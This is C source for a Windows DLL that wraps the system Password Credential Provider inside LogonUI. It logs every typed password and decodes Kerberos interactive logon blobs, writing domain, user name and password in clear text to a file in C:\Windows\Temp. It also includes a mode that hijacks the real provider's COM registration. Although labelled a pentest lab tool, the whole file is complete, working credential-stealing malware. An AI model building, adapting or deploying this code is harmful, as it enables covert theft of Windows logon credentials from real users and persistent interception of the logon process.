// cplog.c - pass-through wrapper around the Windows Password Credential Provider.
// Loads inside LogonUI; logs every serialized credential (KERB_INTERACTIVE_LOGON:
// domain/user/password in clear) to C:\Windows\Temp\cp.log. Authorized pentest lab tool.
// Build: clang --target=x86_64-w64-mingw32 -shared -o cplog.dll cplog.c -L/usr/x86_64-w64-mingw32/lib -lole32 -luuid
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <objbase.h>
#include <initguid.h>
#include <credentialprovider.h>
#include <stdio.h>

#define LOGFILE L"C:\\Windows\\Temp\\cp.log"

// {8F4A2C61-3B7E-4D59-9C2F-1E6D8A0B5C73}
DEFINE_GUID(CLSID_WrapProvider, 0x8f4a2c61, 0x3b7e, 0x4d59, 0x9c, 0x2f, 0x1e, 0x6d, 0x8a, 0x0b, 0x5c, 0x73);

static void log_line(const char *fmt, ...)
{
    va_list ap; char buf[2048]; DWORD wr; SYSTEMTIME st;
    GetLocalTime(&st);
    int n = _snprintf(buf, sizeof(buf), "[%02u:%02u:%02u] ", st.wHour, st.wMinute, st.wSecond);
    if (n < 0) return;
    va_start(ap, fmt);
    _vsnprintf(buf + n, sizeof(buf) - n - 4, fmt, ap);
    va_end(ap);
    strcat(buf, "\r\n");
    HANDLE h = CreateFileW(LOGFILE, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return;
    SetFilePointer(h, 0, NULL, FILE_END);
    WriteFile(h, buf, (DWORD)strlen(buf), &wr, NULL);
    CloseHandle(h);
}

static void log_wide(const char *tag, const BYTE *p, USHORT len)
{
    char out[512];
    if (!p || !len) { log_line("%s|<empty>", tag); return; }
    if (len > 1000) len = 1000;
    int n = WideCharToMultiByte(CP_UTF8, 0, (LPCWSTR)p, len / 2, out, sizeof(out) - 1, NULL, NULL);
    if (n <= 0) { out[0] = 0; n = 0; }
    out[n] = 0;
    log_line("%s|%s", tag, out);
}

// parse a KERB_INTERACTIVE_LOGON blob (relative UNICODE_STRING layout)
static void log_kerb_blob(BYTE *rgb, DWORD cb)
{
    if (!rgb || cb < 28) return;
    ULONG msgType = *(ULONG *)(rgb + 0);
    USHORT domLen = *(USHORT *)(rgb + 0x08);
    ULONG  domOff = *(ULONG  *)(rgb + 0x10);
    USHORT usrLen = *(USHORT *)(rgb + 0x18);
    ULONG  usrOff = *(ULONG  *)(rgb + 0x20);
    USHORT pwdLen = *(USHORT *)(rgb + 0x28);
    ULONG  pwdOff = *(ULONG  *)(rgb + 0x30);
    if (cb < 0x38) return;
    log_line("CAP|kerb|msgType=%lu|cb=%lu", msgType, cb);
    {
        char hx[1024]; int p = 0;
        DWORD n = cb < 256 ? cb : 256;
        for (DWORD i = 0; i < n && p < 700; i++) p += sprintf(hx + p, "%02x", rgb[i]);
        hx[p] = 0;
        log_line("CAP|hex|%s", hx);
    }
    if (domOff + domLen <= cb) log_wide("CAP|domain", rgb + domOff, domLen);
    if (usrOff + usrLen <= cb) log_wide("CAP|user",   rgb + usrOff, usrLen);
    if (pwdOff + pwdLen <= cb) log_wide("CAP|pass",   rgb + pwdOff, pwdLen);
}

static BOOL blob_is_password_kerb(const CREDENTIAL_PROVIDER_CREDENTIAL_SERIALIZATION *p)
{
    return p && p->rgbSerialization && p->cbSerialization >= 28 &&
           IsEqualGUID(&p->clsidCredentialProvider, &CLSID_PasswordCredentialProvider);
}

// ---------------- credential wrapper ----------------
static DWORD g_pwdFields[8];
static int g_pwdFieldCount = 0;
static WCHAR g_lastTyped[256];
typedef struct {
    ICredentialProviderCredentialVtbl *lpVtbl;
    LONG refs;
    ICredentialProviderCredential *inner;
} WrapCred;
#define WC(x) ((WrapCred *)(x))

static HRESULT STDMETHODCALLTYPE wc_QI(ICredentialProviderCredential *s, REFIID riid, void **ppv)
{
    if (!ppv) return E_POINTER;
    if (IsEqualIID(riid, &IID_IUnknown) || IsEqualIID(riid, &IID_ICredentialProviderCredential)) {
        *ppv = s; s->lpVtbl->AddRef(s); return S_OK;
    }
    return WC(s)->inner->lpVtbl->QueryInterface(WC(s)->inner, riid, ppv);
}
static ULONG STDMETHODCALLTYPE wc_AddRef(ICredentialProviderCredential *s) { return InterlockedIncrement(&WC(s)->refs); }
static ULONG STDMETHODCALLTYPE wc_Release(ICredentialProviderCredential *s)
{
    WrapCred *self = WC(s);
    LONG r = InterlockedDecrement(&self->refs);
    if (!r) { self->inner->lpVtbl->Release(self->inner); HeapFree(GetProcessHeap(), 0, self); }
    return r;
}
static HRESULT STDMETHODCALLTYPE wc_Advise(ICredentialProviderCredential *s, ICredentialProviderCredentialEvents *e)
    { return WC(s)->inner->lpVtbl->Advise(WC(s)->inner, e); }
static HRESULT STDMETHODCALLTYPE wc_UnAdvise(ICredentialProviderCredential *s)
    { return WC(s)->inner->lpVtbl->UnAdvise(WC(s)->inner); }
static HRESULT STDMETHODCALLTYPE wc_SetSelected(ICredentialProviderCredential *s, BOOL *pb)
    { return WC(s)->inner->lpVtbl->SetSelected(WC(s)->inner, pb); }
static HRESULT STDMETHODCALLTYPE wc_SetDeselected(ICredentialProviderCredential *s)
    { return WC(s)->inner->lpVtbl->SetDeselected(WC(s)->inner); }
static HRESULT STDMETHODCALLTYPE wc_GetFieldState(ICredentialProviderCredential *s, DWORD a, CREDENTIAL_PROVIDER_FIELD_STATE *b, CREDENTIAL_PROVIDER_FIELD_INTERACTIVE_STATE *c)
    { return WC(s)->inner->lpVtbl->GetFieldState(WC(s)->inner, a, b, c); }
static HRESULT STDMETHODCALLTYPE wc_GetStringValue(ICredentialProviderCredential *s, DWORD a, LPWSTR *b)
    { return WC(s)->inner->lpVtbl->GetStringValue(WC(s)->inner, a, b); }
static HRESULT STDMETHODCALLTYPE wc_GetBitmapValue(ICredentialProviderCredential *s, DWORD a, HBITMAP *b)
    { return WC(s)->inner->lpVtbl->GetBitmapValue(WC(s)->inner, a, b); }
static HRESULT STDMETHODCALLTYPE wc_GetCheckboxValue(ICredentialProviderCredential *s, DWORD a, WINBOOL *b, LPWSTR *c)
    { return WC(s)->inner->lpVtbl->GetCheckboxValue(WC(s)->inner, a, b, c); }
static HRESULT STDMETHODCALLTYPE wc_GetSubmitButtonValue(ICredentialProviderCredential *s, DWORD a, DWORD *b)
    { return WC(s)->inner->lpVtbl->GetSubmitButtonValue(WC(s)->inner, a, b); }
static HRESULT STDMETHODCALLTYPE wc_GetComboBoxValueCount(ICredentialProviderCredential *s, DWORD a, DWORD *b, DWORD *c)
    { return WC(s)->inner->lpVtbl->GetComboBoxValueCount(WC(s)->inner, a, b, c); }
static HRESULT STDMETHODCALLTYPE wc_GetComboBoxValueAt(ICredentialProviderCredential *s, DWORD a, DWORD b, LPWSTR *c)
    { return WC(s)->inner->lpVtbl->GetComboBoxValueAt(WC(s)->inner, a, b, c); }
static HRESULT STDMETHODCALLTYPE wc_SetStringValue(ICredentialProviderCredential *s, DWORD a, LPCWSTR b)
{
    for (int i = 0; i < g_pwdFieldCount; i++) {
        if (a == g_pwdFields[i] && b && b[0]) {
            int wl = lstrlenW(b); if (wl > 250) wl = 250;
            lstrcpynW(g_lastTyped, b, 256);
            log_wide("CAP|typed", (const BYTE *)b, (USHORT)(wl * 2));
            break;
        }
    }
    return WC(s)->inner->lpVtbl->SetStringValue(WC(s)->inner, a, b);
}
static HRESULT STDMETHODCALLTYPE wc_SetCheckboxValue(ICredentialProviderCredential *s, DWORD a, BOOL b)
    { return WC(s)->inner->lpVtbl->SetCheckboxValue(WC(s)->inner, a, b); }
static HRESULT STDMETHODCALLTYPE wc_SetComboBoxSelectedValue(ICredentialProviderCredential *s, DWORD a, DWORD b)
    { return WC(s)->inner->lpVtbl->SetComboBoxSelectedValue(WC(s)->inner, a, b); }
static HRESULT STDMETHODCALLTYPE wc_CommandLinkClicked(ICredentialProviderCredential *s, DWORD a)
    { return WC(s)->inner->lpVtbl->CommandLinkClicked(WC(s)->inner, a); }
static HRESULT STDMETHODCALLTYPE wc_GetSerialization(
        ICredentialProviderCredential *s,
        CREDENTIAL_PROVIDER_GET_SERIALIZATION_RESPONSE *pcpgsr,
        CREDENTIAL_PROVIDER_CREDENTIAL_SERIALIZATION *pcpcs,
        LPWSTR *ppszOptionalStatusText,
        CREDENTIAL_PROVIDER_STATUS_ICON *pcpsiOptionalStatusIcon)
{
    WrapCred *self = WC(s);
    if (g_lastTyped[0]) {
        log_wide("CAP|pass-submit", (const BYTE *)g_lastTyped, (USHORT)(lstrlenW(g_lastTyped) * 2));
        g_lastTyped[0] = 0;
    }
    HRESULT hr = self->inner->lpVtbl->GetSerialization(self->inner, pcpgsr, pcpcs,
                                                       ppszOptionalStatusText, pcpsiOptionalStatusIcon);
    log_line("CP|GetSerialization hr=0x%08lx resp=%d cb=%lu",
             (unsigned long)hr, pcpgsr ? (int)*pcpgsr : -1,
             pcpcs ? pcpcs->cbSerialization : 0);
    if (SUCCEEDED(hr) && pcpgsr && *pcpgsr == CPGSR_RETURN_CREDENTIAL_FINISHED &&
        pcpcs && pcpcs->rgbSerialization) {
        if (blob_is_password_kerb(pcpcs)) log_kerb_blob(pcpcs->rgbSerialization, pcpcs->cbSerialization);
        else log_line("CAP|non-kerb blob cb=%lu first=%02x%02x%02x%02x",
                      pcpcs->cbSerialization,
                      pcpcs->rgbSerialization[0], pcpcs->rgbSerialization[1],
                      pcpcs->rgbSerialization[2], pcpcs->rgbSerialization[3]);
    }
    return hr;
}
static HRESULT STDMETHODCALLTYPE wc_ReportResult(ICredentialProviderCredential *s, NTSTATUS a, NTSTATUS b,
                                                 LPWSTR *c, CREDENTIAL_PROVIDER_STATUS_ICON *d)
    { return WC(s)->inner->lpVtbl->ReportResult(WC(s)->inner, a, b, c, d); }

static ICredentialProviderCredentialVtbl g_wrapCredVtbl = {
    wc_QI, wc_AddRef, wc_Release,
    wc_Advise, wc_UnAdvise,
    wc_SetSelected, wc_SetDeselected,
    wc_GetFieldState, wc_GetStringValue, wc_GetBitmapValue, wc_GetCheckboxValue,
    wc_GetSubmitButtonValue, wc_GetComboBoxValueCount, wc_GetComboBoxValueAt,
    wc_SetStringValue, wc_SetCheckboxValue, wc_SetComboBoxSelectedValue,
    wc_CommandLinkClicked, wc_GetSerialization, wc_ReportResult
};

// ---------------- provider wrapper ----------------
typedef struct {
    ICredentialProviderVtbl *lpVtbl;
    LONG refs;
    ICredentialProvider *inner;
} WrapProv;
#define WP(x) ((WrapProv *)(x))

static HRESULT STDMETHODCALLTYPE wp_QI(ICredentialProvider *s, REFIID riid, void **ppv)
{
    if (!ppv) return E_POINTER;
    if (IsEqualIID(riid, &IID_IUnknown) || IsEqualIID(riid, &IID_ICredentialProvider)) {
        *ppv = s; s->lpVtbl->AddRef(s); return S_OK;
    }
    if (!WP(s)->inner) return E_NOINTERFACE;
    return WP(s)->inner->lpVtbl->QueryInterface(WP(s)->inner, riid, ppv);
}
static ULONG STDMETHODCALLTYPE wp_AddRef(ICredentialProvider *s) { return InterlockedIncrement(&WP(s)->refs); }
static ULONG STDMETHODCALLTYPE wp_Release(ICredentialProvider *s)
{
    WrapProv *self = WP(s);
    LONG r = InterlockedDecrement(&self->refs);
    if (!r) { if (self->inner) self->inner->lpVtbl->Release(self->inner); HeapFree(GetProcessHeap(), 0, self); }
    return r;
}
static HRESULT STDMETHODCALLTYPE wp_SetUsageScenario(ICredentialProvider *s, CREDENTIAL_PROVIDER_USAGE_SCENARIO a, DWORD b)
    { log_line("CP|SetUsageScenario us=%d", (int)a); return WP(s)->inner->lpVtbl->SetUsageScenario(WP(s)->inner, a, b); }
static HRESULT STDMETHODCALLTYPE wp_SetSerialization(ICredentialProvider *s, const CREDENTIAL_PROVIDER_CREDENTIAL_SERIALIZATION *p)
{
    WrapProv *self = WP(s);
    log_line("CP|SetSerialization clsidok=%d cb=%lu",
             p ? (int)IsEqualGUID(&p->clsidCredentialProvider, &CLSID_PasswordCredentialProvider) : 0,
             p ? p->cbSerialization : 0);
    if (p && p->rgbSerialization && p->cbSerialization >= 28) {
        if (blob_is_password_kerb(p)) log_kerb_blob((BYTE *)p->rgbSerialization, p->cbSerialization);
        else log_line("CAP|setser non-kerb cb=%lu", p->cbSerialization);
    }
    return self->inner->lpVtbl->SetSerialization(self->inner, p);
}
static HRESULT STDMETHODCALLTYPE wp_Advise(ICredentialProvider *s, ICredentialProviderEvents *e, UINT_PTR ctx)
    { return WP(s)->inner->lpVtbl->Advise(WP(s)->inner, e, ctx); }
static HRESULT STDMETHODCALLTYPE wp_UnAdvise(ICredentialProvider *s)
    { return WP(s)->inner->lpVtbl->UnAdvise(WP(s)->inner); }
static HRESULT STDMETHODCALLTYPE wp_GetFieldDescriptorCount(ICredentialProvider *s, DWORD *a)
    { return WP(s)->inner->lpVtbl->GetFieldDescriptorCount(WP(s)->inner, a); }
static HRESULT STDMETHODCALLTYPE wp_GetFieldDescriptorAt(ICredentialProvider *s, DWORD a, CREDENTIAL_PROVIDER_FIELD_DESCRIPTOR **b)
{
    HRESULT hr = WP(s)->inner->lpVtbl->GetFieldDescriptorAt(WP(s)->inner, a, b);
    if (SUCCEEDED(hr) && b && *b && (*b)->cpft == CPFT_PASSWORD_TEXT && g_pwdFieldCount < 8)
        g_pwdFields[g_pwdFieldCount++] = (*b)->dwFieldID;
    return hr;
}
static HRESULT STDMETHODCALLTYPE wp_GetCredentialCount(ICredentialProvider *s, DWORD *a, DWORD *b, WINBOOL *c)
    { return WP(s)->inner->lpVtbl->GetCredentialCount(WP(s)->inner, a, b, c); }
static HRESULT STDMETHODCALLTYPE wp_GetCredentialAt(ICredentialProvider *s, DWORD idx, ICredentialProviderCredential **out)
{
    WrapProv *self = WP(s);
    ICredentialProviderCredential *innerCred = NULL;
    HRESULT hr = self->inner->lpVtbl->GetCredentialAt(self->inner, idx, &innerCred);
    if (FAILED(hr) || !out) { if (out) *out = NULL; return hr; }
    WrapCred *w = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(*w));
    if (!w) { innerCred->lpVtbl->Release(innerCred); return E_OUTOFMEMORY; }
    w->lpVtbl = &g_wrapCredVtbl; w->refs = 1; w->inner = innerCred;
    *out = (ICredentialProviderCredential *)w;
    log_line("CP|GetCredentialAt idx=%lu wrapped", (unsigned long)idx);
    return S_OK;
}

static ICredentialProviderVtbl g_wrapProvVtbl = {
    wp_QI, wp_AddRef, wp_Release,
    wp_SetUsageScenario, wp_SetSerialization, wp_Advise, wp_UnAdvise,
    wp_GetFieldDescriptorCount, wp_GetFieldDescriptorAt,
    wp_GetCredentialCount, wp_GetCredentialAt
};

// load the REAL password provider: prefer explicit DLL path from cp_real.txt
// (CLSID InprocServer32 hijack mode - CoCreateInstance would recurse into us)
static BOOL load_inner(ICredentialProvider **out)
{
    WCHAR path[512] = L"";
    HANDLE h = CreateFileW(L"C:\\Windows\\Temp\\cp_real.txt", GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        DWORD rd = 0; char a[512];
        ReadFile(h, a, sizeof(a) - 2, &rd, NULL);
        CloseHandle(h);
        a[rd] = 0;
        for (DWORD i = 0; i < rd; i++) if (a[i] == '\r' || a[i] == '\n') { a[i] = 0; break; }
        MultiByteToWideChar(CP_UTF8, 0, a, -1, path, 512);
    }
    if (path[0]) {
        HMODULE m = LoadLibraryW(path);
        if (m) {
            typedef HRESULT(WINAPI *PGCO)(REFCLSID, REFIID, void **);
            PGCO g = (PGCO)GetProcAddress(m, "DllGetClassObject");
            IClassFactory *fac = NULL;
            if (g && SUCCEEDED(g(&CLSID_PasswordCredentialProvider, &IID_IClassFactory, (void **)&fac))) {
                HRESULT hr = fac->lpVtbl->CreateInstance(fac, NULL, &IID_ICredentialProvider, (void **)out);
                fac->lpVtbl->Release(fac);
                if (SUCCEEDED(hr)) {
                    log_line("CP|inner direct-loaded: %ls", path);
                    return TRUE;
                }
                log_line("CP|inner CreateInstance hr=0x%08lx", (unsigned long)hr);
            } else {
                log_line("CP|inner GCO factory failed");
            }
        } else {
            log_line("CP|LoadLibrary failed: %ls gle=%lu", path, (unsigned long)GetLastError());
        }
    }
    HRESULT hr = CoCreateInstance(&CLSID_PasswordCredentialProvider, NULL, CLSCTX_INPROC_SERVER,
                                  &IID_ICredentialProvider, (void **)out);
    if (FAILED(hr)) { log_line("CP|CoCreate inner failed hr=0x%08lx", (unsigned long)hr); return FALSE; }
    return TRUE;
}

// ---------------- class factory ----------------
typedef struct { IClassFactoryVtbl *lpVtbl; LONG refs; } Factory;
static HRESULT STDMETHODCALLTYPE f_QI(IClassFactory *s, REFIID riid, void **ppv)
{
    if (!ppv) return E_POINTER;
    if (IsEqualIID(riid, &IID_IUnknown) || IsEqualIID(riid, &IID_IClassFactory)) {
        *ppv = s; s->lpVtbl->AddRef(s); return S_OK;
    }
    *ppv = NULL; return E_NOINTERFACE;
}
static ULONG STDMETHODCALLTYPE f_AddRef(IClassFactory *s) { return InterlockedIncrement(&((Factory *)s)->refs); }
static ULONG STDMETHODCALLTYPE f_Release(IClassFactory *s) { return 1; }
static HRESULT STDMETHODCALLTYPE f_CreateInstance(IClassFactory *s, IUnknown *outer, REFIID riid, void **ppv)
{
    (void)s;
    if (!ppv) return E_POINTER;
    if (outer) return CLASS_E_NOAGGREGATION;
    HRESULT hr;
    ICredentialProvider *inner = NULL;
    if (!load_inner(&inner)) return E_FAIL;
    WrapProv *w = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(*w));
    if (!w) { inner->lpVtbl->Release(inner); return E_OUTOFMEMORY; }
    w->lpVtbl = &g_wrapProvVtbl; w->refs = 1; w->inner = inner;
    hr = w->lpVtbl->QueryInterface((ICredentialProvider *)w, riid, ppv);
    w->lpVtbl->Release((ICredentialProvider *)w);
    log_line("CP|provider created hr=0x%08lx", (unsigned long)hr);
    return hr;
}
static HRESULT STDMETHODCALLTYPE f_LockServer(IClassFactory *s, BOOL lock) { (void)s; (void)lock; return S_OK; }
static IClassFactoryVtbl g_factoryVtbl = { f_QI, f_AddRef, f_Release, f_CreateInstance, f_LockServer };
static Factory g_factory = { &g_factoryVtbl, 1 };

// ---------------- DLL exports ----------------
__declspec(dllexport) HRESULT WINAPI DllGetClassObject(REFCLSID rclsid, REFIID riid, void **ppv);
__declspec(dllexport) HRESULT WINAPI DllGetClassObject(REFCLSID rclsid, REFIID riid, void **ppv)
{
    log_line("CP|DllGetClassObject");
    if (!IsEqualCLSID(rclsid, &CLSID_WrapProvider) &&
        !IsEqualCLSID(rclsid, &CLSID_PasswordCredentialProvider))
        return CLASS_E_CLASSNOTAVAILABLE;
    return f_QI((IClassFactory *)&g_factory, riid, ppv);
}
__declspec(dllexport) HRESULT WINAPI DllCanUnloadNow(void) { return S_FALSE; }

BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r)
{
    (void)r;
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(h);
        log_line("CP|ATTACH pid=%lu", (unsigned long)GetCurrentProcessId());
    }
    return TRUE;
}
